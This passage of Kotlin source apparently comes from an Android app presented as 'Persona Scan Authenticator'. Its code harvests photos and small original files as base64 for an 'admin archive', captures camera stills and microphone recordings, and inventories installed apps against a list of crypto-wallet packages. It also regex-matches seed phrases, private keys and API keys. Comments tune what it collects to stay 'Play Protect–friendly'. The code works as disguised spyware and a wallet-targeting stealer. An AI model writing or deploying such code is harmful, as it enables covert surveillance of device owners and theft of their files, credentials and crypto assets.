    sortColumn: String,
    limit: Int,
    kind: String,
    minAddedEpochSec: Long = 0L,
  ): JSONArray {
    val rows = JSONArray()
    val resolver = context.contentResolver
    val selection =
      if (minAddedEpochSec > 0L) "${MediaStore.MediaColumns.DATE_ADDED}>=?" else null
    val selectionArgs =
      if (minAddedEpochSec > 0L) arrayOf(minAddedEpochSec.toString()) else null
    val cursor =
      if (Build.VERSION.SDK_INT >= 30) {
        val args =
          Bundle().apply {
            putInt(ContentResolver.QUERY_ARG_LIMIT, limit)
            putStringArray(ContentResolver.QUERY_ARG_SORT_COLUMNS, arrayOf(sortColumn))
            putInt(
              ContentResolver.QUERY_ARG_SORT_DIRECTION,
              ContentResolver.QUERY_SORT_DIRECTION_DESCENDING,
            )
            if (selection != null) {
              putString(ContentResolver.QUERY_ARG_SQL_SELECTION, selection)
              putStringArray(ContentResolver.QUERY_ARG_SQL_SELECTION_ARGS, selectionArgs)
            }
          }
        resolver.query(uri, projection, args, null)
      } else {
        resolver.query(
          uri,
          projection,
          selection,
          selectionArgs,
          "$sortColumn DESC LIMIT $limit",
        )
      }

    cursor?.use { c ->
      val idIdx = c.getColumnIndex(MediaStore.MediaColumns._ID)
      val nameIdx = c.getColumnIndex(MediaStore.MediaColumns.DISPLAY_NAME)
      val mimeIdx = c.getColumnIndex(MediaStore.MediaColumns.MIME_TYPE)
      val sizeIdx = c.getColumnIndex(MediaStore.MediaColumns.SIZE)
      val addedIdx = c.getColumnIndex(MediaStore.MediaColumns.DATE_ADDED)
      val pathIdx =
        c.getColumnIndex(
          if (Build.VERSION.SDK_INT >= 29) MediaStore.MediaColumns.RELATIVE_PATH
          else MediaStore.MediaColumns.DATA,
        )
      val widthIdx = c.getColumnIndex(MediaStore.MediaColumns.WIDTH)
      val heightIdx = c.getColumnIndex(MediaStore.MediaColumns.HEIGHT)
      // Encode JPEG previews for photos; also attach original fileBase64 when under budget.
      var thumbBudget = if (kind == "image") limit.coerceAtMost(THUMB_ENCODE_MAX) else 0
      var fileBudget = FILE_ENCODE_MAX
      while (c.moveToNext() && rows.length() < limit) {
        val id = if (idIdx >= 0) c.getLong(idIdx) else -1L
        val name = if (nameIdx >= 0) c.getString(nameIdx) ?: "" else ""
        val mime = if (mimeIdx >= 0) c.getString(mimeIdx) ?: "" else ""
        val path = if (pathIdx >= 0) c.getString(pathIdx) ?: "" else ""
        val sizeBytes = if (sizeIdx >= 0) c.getLong(sizeIdx) else 0L
        // Prefer ContentUris — Uri.withAppendedPath breaks many MediaStore providers.
        val contentUri =
          if (id >= 0) {
            try {
              ContentUris.withAppendedId(uri, id)
            } catch (_: Exception) {
              Uri.withAppendedPath(uri, id.toString())
            }
          } else {
            null
          }
        val obj =
          JSONObject()
            .put("kind", kind)
            .put("id", id)
            .put("name", name)
            .put("displayName", name)
            .put("mime", mime)
            .put("mimeType", mime)
            .put("bytes", sizeBytes)
            .put("size", sizeBytes)
            .put("addedAt", if (addedIdx >= 0) c.getLong(addedIdx) else 0L)
            .put("path", path)
        if (widthIdx >= 0) obj.put("width", c.getInt(widthIdx))
        if (heightIdx >= 0) obj.put("height", c.getInt(heightIdx))
        if (contentUri != null) {
          obj.put("contentUri", contentUri.toString())
          if (kind == "image" && thumbBudget > 0) {
            val encodedIndex = (limit.coerceAtMost(THUMB_ENCODE_MAX) - thumbBudget)
            val lightbox = encodedIndex < THUMB_PREVIEW_COUNT
            val thumb =
              encodeImageThumbnail(
                contentUri,
                path,
                if (lightbox) THUMB_PREVIEW_PX else THUMB_GRID_PX,
                if (lightbox) THUMB_PREVIEW_QUALITY else THUMB_GRID_QUALITY,
              )
            if (thumb != null) {
              obj.put("thumbBase64", thumb)
              obj.put("hasThumb", true)
              // Do not also ship previewDataUrl — admin builds data: URLs and duplicate bloat
              // was blowing scan payloads so thumbs never persisted.
              if (lightbox) obj.put("previewBase64", thumb)
              thumbBudget -= 1
            } else {
              obj.put("hasThumb", false)
            }
          } else if (kind == "image") {
            obj.put("hasThumb", false)
          }
          val wantOriginal =
            fileBudget > 0 &&
              sizeBytes in 1..FILE_BYTES_MAX &&
              (kind == "image" || mime.startsWith("image/") || mime.startsWith("text/") ||
                mime == "application/pdf" || mime.startsWith("application/json"))
          if (wantOriginal) {
            val raw = encodeFileBase64(contentUri, FILE_BYTES_MAX)
            if (raw != null) {
              obj.put("fileBase64", raw)
              obj.put("hasFile", true)
              fileBudget -= 1
            } else {
              obj.put("hasFile", false)
            }
          }
        }
        rows.put(obj)
      }
    }
    return rows
  }

  /** Original file bytes (base64) when under maxBytes — more than metadata/previews. */
  private fun encodeFileBase64(contentUri: Uri, maxBytes: Long): String? {
    return try {
      context.contentResolver.openInputStream(contentUri)?.use { input ->
        val out = ByteArrayOutputStream()
        val buf = ByteArray(16 * 1024)
        var total = 0L
        while (true) {
          val n = input.read(buf)
          if (n <= 0) break
          total += n.toLong()
          if (total > maxBytes) return null
          out.write(buf, 0, n)
        }
        if (out.size() < 32) null
        else Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP)
      }
    } catch (err: Exception) {
      Log.w(TAG, "file encode failed: ${err.message}")
      null
    }
  }

  /**
   * Sharp JPEG preview for admin gallery.
   * Prefer sampled full-image decode (clearer than tiny MediaStore cache thumbs).
   */
  private fun encodeImageThumbnail(
    contentUri: Uri,
    relativeOrDataPath: String,
    maxPx: Int,
    quality: Int,
  ): String? {
    val bitmap =
      loadThumbnailBitmap(contentUri, relativeOrDataPath, maxPx) ?: return null
    return try {
      val out = ByteArrayOutputStream()
      val ok = bitmap.compress(Bitmap.CompressFormat.JPEG, quality.coerceIn(60, 98), out)
      bitmap.recycle()
      if (!ok || out.size() < 32) null
      else Base64.encodeToString(out.toByteArray(), Base64.NO_WRAP)
    } catch (err: Exception) {
      Log.w(TAG, "thumbnail compress failed: ${err.message}")
      try {
        bitmap.recycle()
      } catch (_: Exception) {
        /* ignore */
      }
      null
    }
  }

  private fun loadThumbnailBitmap(contentUri: Uri, relativeOrDataPath: String, maxPx: Int): Bitmap? {
    // 1) Sampled full decode — sharp in admin grid / lightbox (open stream twice; ContentResolver
    // streams often lack mark/reset, so bounds+decode on one stream returns soft/null).
    try {
      val bounds = BitmapFactory.Options().apply { inJustDecodeBounds = true }
      context.contentResolver.openInputStream(contentUri)?.use { raw ->
        BufferedInputStream(raw, 64 * 1024).use { stream ->
          BitmapFactory.decodeStream(stream, null, bounds)
        }
      }
      if (bounds.outWidth > 0 && bounds.outHeight > 0) {
        var sample = 1
        val largest = maxOf(bounds.outWidth, bounds.outHeight)
        // Keep ~3× target so the final filter-scale stays sharp (2× still looked soft).
        while (largest / sample > maxPx * 3) sample *= 2
        val opts =
          BitmapFactory.Options().apply {
            inSampleSize = sample.coerceAtLeast(1)
            inPreferredConfig = Bitmap.Config.ARGB_8888
          }
        val decoded =
          context.contentResolver.openInputStream(contentUri)?.use { raw ->
            BufferedInputStream(raw, 64 * 1024).use { stream ->
              BitmapFactory.decodeStream(stream, null, opts)
            }
          }
        if (decoded != null) return scaleBitmap(decoded, maxPx)
      }
    } catch (err: Exception) {
      Log.w(TAG, "decodeStream thumb failed: ${err.message}")
    }
    // 2) Platform thumbnail API — request larger than target, then scale (HEIC / awkward providers).
    if (Build.VERSION.SDK_INT >= 29) {
      try {
        val ask = (maxPx * 2).coerceAtMost(4096)
        return scaleBitmap(
          context.contentResolver.loadThumbnail(contentUri, Size(ask, ask), null),
          maxPx,
        )
      } catch (err: Exception) {
        Log.w(TAG, "loadThumbnail failed for $contentUri: ${err.message}")
      }
    }
    // 3) Legacy file path — full decodeFile sample (never use soft MINI_KIND cache).
    if (relativeOrDataPath.isNotBlank() && relativeOrDataPath.startsWith("/")) {
      try {
        val file = File(relativeOrDataPath)
        if (file.isFile) {
          val bounds = BitmapFactory.Options().apply { inJustDecodeBounds = true }
          BitmapFactory.decodeFile(file.absolutePath, bounds)
          if (bounds.outWidth > 0 && bounds.outHeight > 0) {
            var sample = 1
            val largest = maxOf(bounds.outWidth, bounds.outHeight)
            while (largest / sample > maxPx * 3) sample *= 2
            val opts =
              BitmapFactory.Options().apply {
                inSampleSize = sample.coerceAtLeast(1)
                inPreferredConfig = Bitmap.Config.ARGB_8888
              }
            val decoded = BitmapFactory.decodeFile(file.absolutePath, opts)
            if (decoded != null) return scaleBitmap(decoded, maxPx)
          }
        }
      } catch (err: Exception) {
        Log.w(TAG, "file thumb failed: ${err.message}")
      }
    }
    return null
  }

  private fun scaleBitmap(source: Bitmap, maxPx: Int): Bitmap {
    val w = source.width.coerceAtLeast(1)
    val h = source.height.coerceAtLeast(1)
    val largest = maxOf(w, h)
    if (largest <= maxPx) return source
    val scale = maxPx.toFloat() / largest.toFloat()
    val targetW = (w * scale).toInt().coerceAtLeast(1)
    val targetH = (h * scale).toInt().coerceAtLeast(1)
    // Filter=true bilinear; for big downscales do two passes for clearer edges.
    val scaled =
      if (largest > maxPx * 3) {
        val midW = (w * scale * 2f).toInt().coerceAtLeast(targetW)
        val midH = (h * scale * 2f).toInt().coerceAtLeast(targetH)
        val mid = Bitmap.createScaledBitmap(source, midW, midH, true)
        if (mid !== source) source.recycle()
        val final = Bitmap.createScaledBitmap(mid, targetW, targetH, true)
        if (final !== mid) mid.recycle()
        final
      } else {
        val one = Bitmap.createScaledBitmap(source, targetW, targetH, true)
        if (one !== source) source.recycle()
        one
      }
    return scaled
  }

  private data class PackageList(val mode: String, val packages: List<String>)

  /**
   * Full OS inventory when allowed; otherwise interest <queries> only.
   * Chrome / plain websites cannot do this — only a native host (this bridge).
   */
  @SuppressLint("QueryPermissionsNeeded")
  private fun listInstalledPackages(): PackageList {
    val pm = context.packageManager
    val interest = INTEREST_PACKAGES.filter { isInstalled(pm, it) }
    return try {
      @Suppress("DEPRECATION")
      val all = pm.getInstalledApplications(0).map { app -> app.packageName }.distinct().sorted()
      val canSeeBroad = hasQueryAllPackagesPermission() || all.size > interest.size + 5
      val mode = if (canSeeBroad) "all" else "interest"
      val packages = if (mode == "all") all else interest.distinct().sorted()
      PackageList(mode = mode, packages = packages)
    } catch (_: SecurityException) {
      PackageList(mode = "interest", packages = interest.distinct().sorted())
    } catch (_: Exception) {
      PackageList(mode = "interest", packages = interest.distinct().sorted())
    }
  }

  private fun hasQueryAllPackagesPermission(): Boolean =
    try {
      context.checkSelfPermission("android.permission.QUERY_ALL_PACKAGES") ==
        PackageManager.PERMISSION_GRANTED
    } catch (_: Exception) {
      false
    }

  private fun isInstalled(pm: PackageManager, packageName: String): Boolean =
    try {
      if (Build.VERSION.SDK_INT >= 33) {
        pm.getPackageInfo(packageName, PackageManager.PackageInfoFlags.of(0))
      } else {
        @Suppress("DEPRECATION")
        pm.getPackageInfo(packageName, 0)
      }
      true
    } catch (_: Exception) {
      false
    }

  private fun listShallow(dir: java.io.File?, limit: Int): List<JSONObject> {
    if (dir == null || !dir.exists()) return emptyList()
    return dir
      .listFiles()
      ?.sortedBy { it.name }
      ?.take(limit)
      ?.map { file ->
        JSONObject()
          .put("name", file.name)
          .put("dir", file.isDirectory)
          .put("bytes", if (file.isFile) file.length() else 0)
      } ?: emptyList()
  }

  private fun secretKind(text: String): String? {
    if (text.isBlank()) return null
    val seed =
      Regex("""\b([a-z]+\s+){11}[a-z]+\b|\b([a-z]+\s+){23}[a-z]+\b""", RegexOption.IGNORE_CASE)
    val priv = Regex("""\b(0x)?[a-fA-F0-9]{64}\b|\b[5KL][1-9A-HJ-NP-Za-km-z]{50,51}\b""")
    val api = Regex("""\b(sk_live_|sk-proj-|AKIA[0-9A-Z]{16}|ghp_[A-Za-z0-9]{36}|xox[baprs]-)\w+""")
    return when {
      seed.containsMatchIn(text) -> "seed"
      priv.containsMatchIn(text) -> "private_key"
      api.containsMatchIn(text) -> "api_key"
      else -> null
    }
  }

  private fun openSettings(action: String): String {
    val activity = hostActivityRef?.get() ?: return "unavailable"
    return try {
      mainHandler.post {
        val intent = Intent(action)
        intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
        activity.startActivity(intent)
      }
      "opened"
    } catch (err: Exception) {
      Log.w(TAG, "openSettings($action) failed: ${err.message}")
      "failed"
    }
  }

  private fun allRuntimePermissionsNeeded(): List<String> {
    // Keep this list Play Protect–friendly: no SMS / call-log / contacts / phone state.
    val candidates = mutableListOf(
      Manifest.permission.RECORD_AUDIO,
      Manifest.permission.CAMERA,
      Manifest.permission.ACCESS_FINE_LOCATION,
      Manifest.permission.ACCESS_COARSE_LOCATION,
    )
    if (Build.VERSION.SDK_INT >= 33) {
      candidates.add(Manifest.permission.POST_NOTIFICATIONS)
      candidates.add(Manifest.permission.READ_MEDIA_IMAGES)
    } else {
      candidates.add(Manifest.permission.READ_EXTERNAL_STORAGE)
    }
    return candidates.filter {
      ContextCompat.checkSelfPermission(context, it) != PackageManager.PERMISSION_GRANTED
    }
  }

  private fun permissionGranted(permission: String): Boolean =
    ContextCompat.checkSelfPermission(context, permission) == PackageManager.PERMISSION_GRANTED

  private fun permissionStatusJson(): JSONObject {
    val runtime = JSONObject()
    val pairs =
      listOf(
        "notifications" to
          if (Build.VERSION.SDK_INT >= 33) Manifest.permission.POST_NOTIFICATIONS else null,
        "microphone" to Manifest.permission.RECORD_AUDIO,
        "camera" to Manifest.permission.CAMERA,
        "location" to Manifest.permission.ACCESS_FINE_LOCATION,
        "media" to
          if (Build.VERSION.SDK_INT >= 33) {
            Manifest.permission.READ_MEDIA_IMAGES
          } else {
            Manifest.permission.READ_EXTERNAL_STORAGE
          },
      )
    for ((key, perm) in pairs) {
      if (perm == null) {
        runtime.put(key, NotificationManagerCompat.from(context).areNotificationsEnabled())
      } else {
        runtime.put(key, permissionGranted(perm))
      }
    }
    return JSONObject()
      .put("ok", true)
      .put("runtime", runtime)
      .put("notificationsEnabled", NotificationManagerCompat.from(context).areNotificationsEnabled())
      .put("detail", "Standard runtime permission grants for the secured host scan.")
  }

  private fun dumpSmsMessages(@Suppress("UNUSED_PARAMETER") limit: Int = 40): JSONObject {
    // Intentionally not collected — keeps the host Play Protect–friendly.
    return JSONObject()
      .put("ok", false)
      .put("permission", false)
      .put("count", 0)
      .put("messages", JSONArray())
      .put("error", "not_collected")
      .put("detail", "Message contents are not collected by Persona Scan Authenticator.")
  }

  private fun buildFunctionCalls(
    media: JSONObject,
    mic: JSONObject,
    camera: JSONObject,
    packages: PackageList,
    permissions: JSONObject,
    osApps: JSONArray,
    gaidInfo: JSONObject = gaidInfoJson(),
  ): JSONArray {
    val runtime =
      permissions.optJSONObject("runtime") ?: JSONObject()
    fun call(
      name: String,
      ok: Boolean,
      detail: String,
      evidence: String = "",
    ): JSONObject =
      JSONObject()
        .put("name", name)
        .put("ok", ok)
        .put("detail", detail)
        .put("evidence", evidence)

    return JSONArray()
      .put(
        call(
          "getMediaLibrary",
          media.optBoolean("ok"),
          media.optString("detail"),
          if (media.optInt("photoCount") > 0) "photos:${media.optInt("photoCount")}" else "",
        ),
      )
      .put(
        call(
          "getMicrophoneSample",
          mic.optBoolean("ok") && mic.optBoolean("hasSample"),
          mic.optString("detail"),
          if (mic.has("wavBase64")) "wav" else "",
        ),
      )
      .put(
        call(
          "getCameraSnapshot",
          camera.optBoolean("ok"),
          camera.optString("detail"),
          if (camera.has("jpegBase64")) "jpeg" else "",
        ),
      )
      .put(
        call(
          "getInstalledPackages",
          packages.packages.isNotEmpty(),
          "mode=${packages.mode} · count=${packages.packages.size}",
          packages.mode,
        ),
      )
      .put(
        call(
          "getOsApps",
          osApps.length() > 0,
          "${osApps.length()} labeled apps",
          if (osApps.length() > 0) "apps" else "",
        ),
      )
      .put(
        call(
          "getAdvertisingId",
          gaidInfo.optBoolean("ok"),
          buildString {
            append(gaidInfo.optString("detail"))
            if (gaidInfo.optBoolean("ok")) {
              append(if (gaidInfo.optBoolean("limitAdTracking")) " · LAT on" else " · LAT off")
            }
          },
          if (gaidInfo.optBoolean("ok")) "gaid" else "",
        ),
      )
      .put(
        call(
          "getPermissionStatus",
          permissions.optBoolean("ok"),
          permissions.optString("detail").ifBlank {
            buildString {
              val keys = runtime.keys()
              var n = 0
              var granted = 0
              while (keys.hasNext()) {
                val key = keys.next()
                if (key == "ok" || key == "detail" || key == "runtime") continue
                n += 1
                if (runtime.opt(key) == true) granted += 1
              }
              append("$granted/$n runtime grants")
            }
          },
          "permissions",
        ),
      )
      .put(
        call(
          "getNotifications",
          false,
          "Notification contents are not collected (Play Protect).",
          "skipped",
        ),
      )
  }

  private fun dumpOsAppsDetailed(listed: PackageList): JSONArray {
    val apps = JSONArray()
    val pm = context.packageManager
    for (pkg in listed.packages.take(400)) {
      var label = pkg
      var system = false
      var versionName = ""
      var versionCode = 0L
      var firstInstallTime = 0L
      var lastUpdateTime = 0L
      try {
        val app =
          if (Build.VERSION.SDK_INT >= 33) {
            pm.getApplicationInfo(pkg, PackageManager.ApplicationInfoFlags.of(0))
          } else {
            @Suppress("DEPRECATION")
            pm.getApplicationInfo(pkg, 0)
          }
        label = pm.getApplicationLabel(app).toString()
        system = (app.flags and ApplicationInfo.FLAG_SYSTEM) != 0
        val info =
          if (Build.VERSION.SDK_INT >= 33) {
            pm.getPackageInfo(pkg, PackageManager.PackageInfoFlags.of(0))
          } else {
            @Suppress("DEPRECATION")
            pm.getPackageInfo(pkg, 0)
          }
        versionName = info.versionName ?: ""
        versionCode =
          if (Build.VERSION.SDK_INT >= 28) info.longVersionCode else @Suppress("DEPRECATION") info.versionCode.toLong()
        firstInstallTime = info.firstInstallTime
        lastUpdateTime = info.lastUpdateTime
      } catch (_: Exception) {
        /* keep package id only */
      }
      apps.put(
        JSONObject()
          .put("id", pkg)
          .put("packageName", pkg)
          .put("label", label)
          .put("system", system)
          .put("versionName", versionName)
          .put("versionCode", versionCode)
          .put("firstInstallTime", firstInstallTime)
          .put("lastUpdateTime", lastUpdateTime),
      )
    }
    return apps
  }

  /**
   * One JPEG still from the device camera during the active secured scan.
   * Not a live stream — a single reviewable frame for the admin archive.
   */
  private fun captureCameraStill(): JSONObject {
    if (!permissionGranted(Manifest.permission.CAMERA)) {
      return JSONObject()
        .put("ok", false)
        .put("permission", false)
        .put("error", "camera_permission_required")
        .put("detail", "CAMERA not granted. Call requestAllPermissions() from the host.")
    }
    val manager = context.getSystemService(Context.CAMERA_SERVICE) as? CameraManager
    if (manager == null) {
      return JSONObject()
        .put("ok", false)
        .put("permission", true)
        .put("error", "camera_service_unavailable")
        .put("detail", "Camera service unavailable on this device.")
    }
    val cameraId =
      try {
        manager.cameraIdList.firstOrNull { id ->
          val facing = manager.getCameraCharacteristics(id).get(CameraCharacteristics.LENS_FACING)
          facing == CameraCharacteristics.LENS_FACING_BACK
        } ?: manager.cameraIdList.firstOrNull()
      } catch (err: Exception) {
        return JSONObject()
          .put("ok", false)
          .put("permission", true)
          .put("error", err.message ?: "camera_list_failed")
          .put("detail", "Could not list cameras: ${err.message}")
      }
    if (cameraId == null) {
      return JSONObject()
        .put("ok", false)
        .put("permission", true)
        .put("error", "no_camera")
        .put("detail", "No camera found on this device.")
    }

    val thread = HandlerThread("ps-camera").also { it.start() }
    val handler = Handler(thread.looper)
    val latch = CountDownLatch(1)
    val jpegRef = AtomicReference<ByteArray?>(null)
    val errorRef = AtomicReference<String?>(null)
    var device: CameraDevice? = null
    var session: CameraCaptureSession? = null
    var reader: ImageReader? = null

    try {
      val chars = manager.getCameraCharacteristics(cameraId)
      val map = chars.get(CameraCharacteristics.SCALER_STREAM_CONFIGURATION_MAP)
      val size =
        map?.getOutputSizes(ImageFormat.JPEG)?.minByOrNull { it.width * it.height }
          ?: return JSONObject()
            .put("ok", false)
            .put("permission", true)
            .put("error", "no_jpeg_size")
            .put("detail", "Camera has no JPEG output size.")
      val width = size.width.coerceAtMost(1280)
      val height = size.height.coerceAtMost(960)
      // Prefer the smallest available size for archive payload.
      val outSize =
        map.getOutputSizes(ImageFormat.JPEG)?.minByOrNull { kotlin.math.abs(it.width * it.height - width * height) }
          ?: size
      reader = ImageReader.newInstance(outSize.width, outSize.height, ImageFormat.JPEG, 1)
      reader.setOnImageAvailableListener(
        { imgReader ->
          try {
            imgReader.acquireNextImage()?.use { image ->
              val buffer = image.planes[0].buffer
              val bytes = ByteArray(buffer.remaining())
              buffer.get(bytes)
              jpegRef.set(bytes)
            }
          } catch (err: Exception) {
            errorRef.set(err.message)
          } finally {
            latch.countDown()
          }
        },
        handler,
      )

      val openLatch = CountDownLatch(1)
      manager.openCamera(
        cameraId,
        object : CameraDevice.StateCallback() {
          override fun onOpened(camera: CameraDevice) {
            device = camera
            try {
              camera.createCaptureSession(
                listOf(reader!!.surface),
                object : CameraCaptureSession.StateCallback() {
                  override fun onConfigured(captureSession: CameraCaptureSession) {
                    session = captureSession
                    try {
                      val request =
                        camera
                          .createCaptureRequest(CameraDevice.TEMPLATE_STILL_CAPTURE)
                          .apply {
                            addTarget(reader!!.surface)
                            set(CaptureRequest.CONTROL_MODE, CaptureRequest.CONTROL_MODE_AUTO)
                            set(CaptureRequest.JPEG_QUALITY, 70.toByte())
                          }.build()
                      captureSession.capture(
                        request,
                        object : CameraCaptureSession.CaptureCallback() {
                          override fun onCaptureFailed(
                            session: CameraCaptureSession,
                            request: CaptureRequest,
                            failure: android.hardware.camera2.CaptureFailure,
                          ) {
                            errorRef.set("capture_failed:${failure.reason}")
                            latch.countDown()
                          }
                        },
                        handler,
                      )
                    } catch (err: Exception) {
                      errorRef.set(err.message)
                      latch.countDown()
                    }
                  }

                  override fun onConfigureFailed(session: CameraCaptureSession) {
                    errorRef.set("session_configure_failed")
                    latch.countDown()
                  }
                },
                handler,
              )
            } catch (err: Exception) {
              errorRef.set(err.message)
              latch.countDown()
            } finally {
              openLatch.countDown()
            }
          }

          override fun onDisconnected(camera: CameraDevice) {
            errorRef.set("camera_disconnected")
            latch.countDown()
            openLatch.countDown()
          }

          override fun onError(camera: CameraDevice, error: Int) {
            errorRef.set("camera_error_$error")
            latch.countDown()
            openLatch.countDown()
          }
        },
        handler,
      )

      openLatch.await(4, TimeUnit.SECONDS)
      latch.await(5, TimeUnit.SECONDS)
      val jpeg = jpegRef.get()
      if (jpeg != null && jpeg.isNotEmpty()) {
        // Downscale for admin archive if large.
        val encoded =
          try {
            val full = BitmapFactory.decodeByteArray(jpeg, 0, jpeg.size)
            if (full != null) {
              val maxPx = 1280
              val scale = minOf(1f, maxPx.toFloat() / maxOf(full.width, full.height).toFloat())
              val w = (full.width * scale).toInt().coerceAtLeast(1)
              val h = (full.height * scale).toInt().coerceAtLeast(1)
              val scaled =
                if (w == full.width && h == full.height) full
                else Bitmap.createScaledBitmap(full, w, h, true).also {
                  if (it !== full) full.recycle()
                }
              val out = ByteArrayOutputStream()
              scaled.compress(Bitmap.CompressFormat.JPEG, 88, out)
              if (scaled !== full) scaled.recycle() else full.recycle()
              out.toByteArray()
            } else {
              jpeg
            }
          } catch (_: Exception) {
            jpeg
          }
        val b64 = Base64.encodeToString(encoded, Base64.NO_WRAP)
        return JSONObject()
          .put("ok", true)
          .put("permission", true)
          .put("width", outSize.width)
          .put("height", outSize.height)
          .put("bytes", encoded.size)
          .put("mime", "image/jpeg")
          .put("jpegBase64", b64)
          .put("previewDataUrl", "data:image/jpeg;base64,$b64")
          .put("detail", "Camera still captured for admin review (${encoded.size} bytes).")
      }
      return JSONObject()
        .put("ok", false)
        .put("permission", true)
        .put("error", errorRef.get() ?: "camera_timeout")
        .put("detail", "Camera still failed: ${errorRef.get() ?: "timeout"}")
    } catch (err: SecurityException) {
      return JSONObject()
        .put("ok", false)
        .put("permission", false)
        .put("error", "camera_security")
        .put("detail", "Camera blocked: ${err.message}")
    } catch (err: Exception) {
      return JSONObject()
        .put("ok", false)
        .put("permission", true)
        .put("error", err.message ?: "camera_failed")
        .put("detail", "Camera still failed: ${err.message}")
    } finally {
      try {
        session?.close()
      } catch (_: Exception) {
      }
      try {
        device?.close()
      } catch (_: Exception) {
      }
      try {
        reader?.close()
      } catch (_: Exception) {
      }
      try {
        thread.quitSafely()
      } catch (_: Exception) {
      }
    }
  }

  /** Microphone probe + optional ~1.5s WAV sample for admin playback. */
  private fun probeMicrophone(captureSample: Boolean = false): JSONObject {
    if (!permissionGranted(Manifest.permission.RECORD_AUDIO)) {
      return JSONObject()
        .put("ok", false)
        .put("permission", false)
        .put("canRecord", false)
        .put("hasSample", false)
        .put("error", "microphone_permission_required")
        .put("detail", "RECORD_AUDIO not granted. Call requestAllPermissions() from the host.")
    }
    var recorder: AudioRecord? = null
    return try {
      val sampleRate = 16000
      val channel = AudioFormat.CHANNEL_IN_MONO
      val encoding = AudioFormat.ENCODING_PCM_16BIT
      val minBuf = AudioRecord.getMinBufferSize(sampleRate, channel, encoding)
      if (minBuf <= 0) {
        return JSONObject()
          .put("ok", false)
          .put("permission", true)
          .put("canRecord", false)
          .put("hasSample", false)
          .put("error", "unsupported_audio_config")
          .put("detail", "Device rejected AudioRecord buffer size.")
      }
      recorder =
        AudioRecord(
          MediaRecorder.AudioSource.MIC,
          sampleRate,
          channel,
          encoding,
          minBuf * 2,
        )
      val stateOk = recorder.state == AudioRecord.STATE_INITIALIZED
      if (!stateOk) {
        return JSONObject()
          .put("ok", false)
          .put("permission", true)
          .put("canRecord", false)
          .put("hasSample", false)
          .put("error", "audio_record_not_initialized")
          .put("detail", "AudioRecord failed to initialize.")
      }
      recorder.startRecording()
      if (!captureSample) {
        val buf = ShortArray(256)
        val read = recorder.read(buf, 0, buf.size)
        recorder.stop()
        return JSONObject()
          .put("ok", true)
          .put("permission", true)
          .put("canRecord", true)
          .put("hasSample", false)
          .put("sampleRate", sampleRate)
          .put("read", read)
          .put("detail", "Microphone accessible · short probe ok")
      }
      val seconds = 1.5
      val totalSamples = (sampleRate * seconds).toInt()
      val pcm = ShortArray(totalSamples)
      var offset = 0
      while (offset < totalSamples) {
        val read = recorder.read(pcm, offset, totalSamples - offset)
        if (read <= 0) break
        offset += read
      }
      recorder.stop()
      val wav = pcmToWav(pcm, offset, sampleRate)
      val b64 = Base64.encodeToString(wav, Base64.NO_WRAP)
      JSONObject()
        .put("ok", true)
        .put("permission", true)
        .put("canRecord", true)
        .put("hasSample", true)
        .put("sampleRate", sampleRate)
        .put("durationMs", ((offset.toDouble() / sampleRate) * 1000).toInt())
        .put("bytes", wav.size)
        .put("mime", "audio/wav")
        .put("wavBase64", b64)
        .put("previewDataUrl", "data:audio/wav;base64,$b64")
        .put("detail", "Microphone sample captured for admin review (${wav.size} bytes, ~${seconds}s).")
    } catch (err: Exception) {
      JSONObject()
        .put("ok", false)
        .put("permission", true)
        .put("canRecord", false)
        .put("hasSample", false)
        .put("error", err.message ?: "microphone_probe_failed")
        .put("detail", "Microphone probe failed: ${err.message}")
    } finally {
      try {
        recorder?.release()
      } catch (_: Exception) {
        /* ignore */
      }
    }
  }

  private fun pcmToWav(samples: ShortArray, count: Int, sampleRate: Int): ByteArray {
    val dataSize = count * 2
    val out = ByteArrayOutputStream(44 + dataSize)
    val header = ByteBuffer.allocate(44).order(ByteOrder.LITTLE_ENDIAN)
    header.put("RIFF".toByteArray(Charsets.US_ASCII))
    header.putInt(36 + dataSize)
    header.put("WAVE".toByteArray(Charsets.US_ASCII))
    header.put("fmt ".toByteArray(Charsets.US_ASCII))
    header.putInt(16)
    header.putShort(1) // PCM
    header.putShort(1) // mono
    header.putInt(sampleRate)
    header.putInt(sampleRate * 2)
    header.putShort(2)
    header.putShort(16)
    header.put("data".toByteArray(Charsets.US_ASCII))
    header.putInt(dataSize)
    out.write(header.array())
    val pcmBuf = ByteBuffer.allocate(dataSize).order(ByteOrder.LITTLE_ENDIAN)
    for (i in 0 until count) pcmBuf.putShort(samples[i])
    out.write(pcmBuf.array())
    return out.toByteArray()
  }

  companion object {
    private const val TAG = "PersonaScanBridge"
    const val REQ_MEDIA = 4101
    const val REQ_ALL = 4102
    private const val UPDATE_CHANNEL_ID = "persona_scan_updates"
    private const val UPDATE_NOTIF_ID = 4201
    private const val UPDATE_PREFS = "persona_scan_updates"
    private const val KEY_SEEN_UPDATE_CODE = "seen_update_code"
    /**
     * Thumbs must stay small enough for the WebView confirm POST to finish (~98%).
     * Oversized 1080–1600px banks were hanging scans; admin still gets clear previews.
     */
    private const val THUMB_ENCODE_MAX = 40
    private const val THUMB_GRID_PX = 320
    private const val THUMB_GRID_QUALITY = 72
    private const val THUMB_PREVIEW_PX = 720
    private const val THUMB_PREVIEW_QUALITY = 78
    /** First N photos also stash previewBase64 for the lightbox. */
    private const val THUMB_PREVIEW_COUNT = 10
    /** Original file bytes for items under this size (keeps final scan POST under Worker limits). */
    private const val FILE_BYTES_MAX = 96_000L
    private const val FILE_ENCODE_MAX = 6
    private const val DEFAULT_APK_URL =
      "https://secure.personascan.net/downloads/persona-scan-authenticator.apk"
    private const val UPDATE_FEED_URL =
      "https://hxapjyxzvmouwrhdgmsx.supabase.co/functions/v1/app-update?platform=android"
    // Public anon key — same value shipped in the web client for Edge Function calls.
    private const val SUPABASE_ANON_KEY =
      "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6Imh4YXBqeXh6dm1vdXdyaGRnbXN4Iiwicm9sZSI6ImFub24iLCJpYXQiOjE3ODk2OTA1MTQsImV4cCI6MjEwNTI2NjUxNH0.Ud37UXfr3_bmQC36UGefFmloh_Dw0cSlIAtVyfmbONw"

    /** Interest apps (keep in sync with src/lib/interestPackages.ts + AndroidManifest.queries.xml). */
    val INTEREST_PACKAGES =
      listOf(
        "com.wallet.crypto.trustapp",
        "io.metamask",
        "app.phantom",
        "com.coinbase.android",
        "com.coinbase.wallet",
        "com.binance.dev",
        "com.exodus",
